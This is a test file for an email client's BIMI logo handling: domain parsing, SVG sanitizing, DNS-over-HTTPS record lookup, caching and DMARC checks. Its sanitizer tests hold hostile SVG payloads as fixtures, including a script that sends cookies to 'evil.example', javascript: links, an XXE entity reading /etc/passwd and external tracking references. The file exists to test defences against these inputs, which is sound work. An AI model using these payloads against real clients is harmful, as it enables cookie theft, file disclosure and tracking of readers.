import { bimiLogo, message } from "@cfmail/db/schema";
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import {
  bimiSenders,
  cachedBimiLogo,
  domainOfAddress,
  fetchBimiIndicator,
  normalizeDomain,
  sanitizeSvg,
} from "../src/mail/bimi.ts";
import { applyMigrationsOnce, db, resetDb } from "./support/app.ts";
import { MAILBOX_ID, seedBase, seedThread } from "./support/seed.ts";

const LOGO =
  '<svg xmlns="http://www.w3.org/2000/svg" baseProfile="tiny-ps" viewBox="0 0 64 64"><title>Acme</title><rect width="64" height="64" fill="#f60"/></svg>';

/**
 * Stubs both halves of a lookup: the DoH query for `default._bimi.<domain>`
 * and the HTTPS fetch of whatever `l=` points at.
 */
function stub(options: { record?: string; body?: string; type?: string; status?: number }): {
  fetched: () => string[];
} {
  const fetched: string[] = [];
  vi.stubGlobal("fetch", async (input: string | URL) => {
    const url = new URL(String(input));
    if (url.hostname === "cloudflare-dns.com") {
      const name = url.searchParams.get("name") ?? "";
      return Response.json({
        Status: options.record ? 0 : 3,
        Answer: options.record ? [{ name, type: 16, TTL: 60, data: `"${options.record}"` }] : [],
      });
    }
    fetched.push(url.toString());
    return new Response(options.body ?? LOGO, {
      status: options.status ?? 200,
      headers: { "content-type": options.type ?? "image/svg+xml" },
    });
  });
  return { fetched: () => fetched };
}

afterEach(() => vi.unstubAllGlobals());

describe("normalizeDomain", () => {
  it("lowercases and drops a trailing dot", () => {
    expect(normalizeDomain("GitHub.COM.")).toBe("github.com");
  });

  it("refuses what isn't a domain", () => {
    for (const bad of ["", "localhost", "no_underscores.com", "-lead.com", "x".repeat(300)]) {
      expect(normalizeDomain(bad)).toBeNull();
    }
  });
});

describe("domainOfAddress", () => {
  it("takes the part after the last @", () => {
    expect(domainOfAddress("no-reply@mail.github.com")).toBe("mail.github.com");
    expect(domainOfAddress('"odd@name"@example.com')).toBe("example.com");
  });

  it("returns null without a usable domain", () => {
    expect(domainOfAddress("nobody")).toBeNull();
    expect(domainOfAddress("user@localhost")).toBeNull();
  });
});

describe("sanitizeSvg", () => {
  it("keeps an ordinary indicator intact", () => {
    expect(sanitizeSvg(LOGO)).toContain("<rect");
  });

  it("strips script, handlers and javascript: targets", () => {
    const hostile = `<svg xmlns="http://www.w3.org/2000/svg" onload="steal()">
      <script>fetch('https://evil.example/' + document.cookie)</script>
      <a xlink:href="javascript:alert(1)"><rect width="1" height="1"/></a>
    </svg>`;
    const clean = sanitizeSvg(hostile);
    expect(clean).not.toBeNull();
    expect(clean).not.toMatch(/<script/i);
    expect(clean).not.toMatch(/onload/i);
    expect(clean).not.toMatch(/javascript:/i);
    expect(clean).toContain("<rect");
    expect(sanitizeSvg('<svg x="1"onload="steal()"><rect/></svg>')).toBe(
      '<svg x="1"><rect/></svg>',
    );
  });

  it("refuses anything that reaches off the document", () => {
    // An external reference would let the logo's host see every reader.
    expect(sanitizeSvg('<svg><image href="https://tracker.example/px.png"/></svg>')).toBeNull();
    expect(
      sanitizeSvg('<svg><rect style="fill: url(https://tracker.example/p.svg)"/></svg>'),
    ).toBeNull();
    expect(
      sanitizeSvg('<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]><svg/>'),
    ).toBeNull();
    for (const hostile of [
      '<svg><style>@import "https://track.example/r.css";</style></svg>',
      '<svg><filter><feImage href="https://track.example/p.png"/></filter></svg>',
      '<svg><use xlink:href="https://track.example/s.svg#a"/></svg>',
      '<svg><a href="https://brand.example/"><rect/></a></svg>',
      "<svg><rect fill=\"url('//track.example/p.svg')\"/></svg>",
      "<svg><style>rect{fill:u\\72l(https://track.example/p)}</style></svg>",
      '<svg><rect fill="&#117;rl(https://track.example/p)"/></svg>',
      '<svg><img src="https://track.example/p.png"/></svg>',
      '<svg><link rel="stylesheet" href="#x"/></svg>',
      '<svg><use x="1"href="https://t.example/a.svg#a"/></svg>',
      '<svg><filter><feImage/href="https://track.example/p.png"/></filter></svg>',
    ]) {
      expect(sanitizeSvg(hostile), hostile).toBeNull();
    }
  });

  it("keeps same-document references", () => {
    const svg =
      '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">' +
      '<defs><linearGradient id="g"/><path id="p" d="M0 0h1"/></defs>' +
      '<rect fill="url(#g)"/><use xlink:href="#p"/></svg>';
    expect(sanitizeSvg(svg)).toBe(svg);
  });

  it("refuses an empty result", () => {
    expect(sanitizeSvg("<script>nope()</script>")).toBeNull();
  });
});

describe("fetchBimiIndicator", () => {
  it("follows l= and reports whether the record asserts a mark certificate", async () => {
    const { fetched } = stub({
      record: "v=BIMI1; l=https://cdn.example/logo.svg; a=https://cdn.example/vmc.pem",
    });
    const found = await fetchBimiIndicator("example.com");
    expect(found?.svg).toContain("<rect");
    expect(found?.hasAuthority).toBe(true);
    expect(fetched()).toEqual(["https://cdn.example/logo.svg"]);
  });

  it("is not authoritative without a= ", async () => {
    stub({ record: "v=BIMI1; l=https://cdn.example/logo.svg" });
    expect((await fetchBimiIndicator("example.com"))?.hasAuthority).toBe(false);
  });

  it("returns null when the domain publishes nothing", async () => {
    stub({});
    expect(await fetchBimiIndicator("example.com")).toBeNull();
  });

  it("treats an empty l= as a deliberate opt-out", async () => {
    const { fetched } = stub({ record: "v=BIMI1; l=; a=" });
    expect(await fetchBimiIndicator("example.com")).toBeNull();
    expect(fetched()).toEqual([]);
  });

  it("refuses a non-https indicator", async () => {
    const { fetched } = stub({ record: "v=BIMI1; l=http://cdn.example/logo.svg" });
    expect(await fetchBimiIndicator("example.com")).toBeNull();
    expect(fetched()).toEqual([]);
  });

  it("ignores a TXT record that isn't BIMI", async () => {
    stub({ record: "v=spf1 include:_spf.example.com ~all" });
    expect(await fetchBimiIndicator("example.com")).toBeNull();
  });

  it("refuses a body that isn't an SVG", async () => {
    stub({ record: "v=BIMI1; l=https://cdn.example/logo.svg", body: "<html>nope</html>" });
    expect(await fetchBimiIndicator("example.com")).toBeNull();
  });

  it("refuses an oversized indicator", async () => {
    const huge = `<svg xmlns="http://www.w3.org/2000/svg">${"<rect/>".repeat(20_000)}</svg>`;
    stub({ record: "v=BIMI1; l=https://cdn.example/logo.svg", body: huge });
    expect(await fetchBimiIndicator("example.com")).toBeNull();
  });

  it("refuses a non-2xx response", async () => {
    stub({ record: "v=BIMI1; l=https://cdn.example/logo.svg", status: 404 });
    expect(await fetchBimiIndicator("example.com")).toBeNull();
  });

  it("falls back to the organizational domain when the host publishes nothing", async () => {
    const asked: string[] = [];
    vi.stubGlobal("fetch", async (input: string | URL) => {
      const url = new URL(String(input));
      if (url.hostname !== "cloudflare-dns.com") {
        return new Response(LOGO, { headers: { "content-type": "image/svg+xml" } });
      }
      const name = url.searchParams.get("name") ?? "";
      asked.push(name);
      const record =
        name === "default._bimi.brand.com" ? "v=BIMI1; l=https://cdn.example/l.svg" : null;
      return Response.json({
        Status: record ? 0 : 3,
        Answer: record ? [{ name, type: 16, TTL: 60, data: `"${record}"` }] : [],
      });
    });
    expect((await fetchBimiIndicator("email.brand.com"))?.svg).toContain("<rect");
    expect(asked).toEqual(["default._bimi.email.brand.com", "default._bimi.brand.com"]);
  });

  it("does not fall back past a host's deliberate opt-out", async () => {
    const { fetched } = stub({ record: "v=BIMI1; l=" });
    expect(await fetchBimiIndicator("email.brand.com")).toBeNull();
    expect(fetched()).toEqual([]);
  });

  it("stops reading an indicator streamed past the size cap", async () => {
    let pulled = 0;
    let cancelled = false;
    const chunk = new TextEncoder().encode(`<svg>${" ".repeat(8 * 1024)}`);
    stub({ record: "v=BIMI1; l=https://cdn.example/logo.svg" });
    const dns = globalThis.fetch;
    vi.stubGlobal("fetch", async (input: string | URL) => {
      if (new URL(String(input)).hostname === "cloudflare-dns.com") return dns(input);
      const body = new ReadableStream<Uint8Array>({
        pull(ctrl) {
          pulled++;
          ctrl.enqueue(chunk);
        },
        cancel() {
          cancelled = true;
        },
      });
      return new Response(body, { headers: { "content-type": "image/svg+xml" } });
    });
    expect(await fetchBimiIndicator("example.com")).toBeNull();
    expect(cancelled).toBe(true);
    expect(pulled).toBeLessThan(10);
  });

  it("does not fetch an indicator hosted on an internal address", async () => {
    const { fetched } = stub({ record: "v=BIMI1; l=https://127.0.0.1/logo.svg" });
    expect(await fetchBimiIndicator("example.com")).toBeNull();
    expect(fetched()).toEqual([]);
  });
});

describe("cachedBimiLogo", () => {
  beforeAll(applyMigrationsOnce);

  it("holds a logo cached under looser rules to the current sanitizer", async () => {
    const svg = '<svg><style>@import "https://track.example/r.css";</style><rect/></svg>';
    const row = {
      domain: "stale-rules.example",
      status: "ok" as const,
      svg,
      fetchedAt: new Date(),
      expiresAt: new Date(Date.now() + 60_000),
    };
    await db()
      .insert(bimiLogo)
      .values(row)
      .onConflictDoUpdate({ target: bimiLogo.domain, set: row });
    expect(await cachedBimiLogo(db(), "stale-rules.example")).toBeNull();
  });
});

describe("bimiSenders", () => {
  beforeEach(async () => {
    await resetDb();
    await seedBase(db());
  });

  it("lists a sender only when every inbound message of theirs passed DMARC", async () => {
    const { threadId, messageId } = await seedThread(db());
    await db().delete(message);
    const add = (id: string, fromAddr: string, dmarc?: string, direction: "in" | "out" = "in") =>
      db()
        .insert(message)
        .values({
          id,
          mailboxId: MAILBOX_ID,
          threadId,
          direction,
          fromAddr,
          spamAuth: dmarc ? { dmarc } : null,
        });
    await add(messageId, "News@Brand.test", "pass");
    await add("m-forged-1", "x@forged.test", "pass");
    await add("m-forged-2", "x@forged.test", "fail");
    await add("m-unchecked", "y@unchecked.test");
    await add("m-out", "me@ours.test", "pass", "out");

    expect((await bimiSenders(db(), [threadId])).get(threadId)).toEqual(["news@brand.test"]);
  });
});
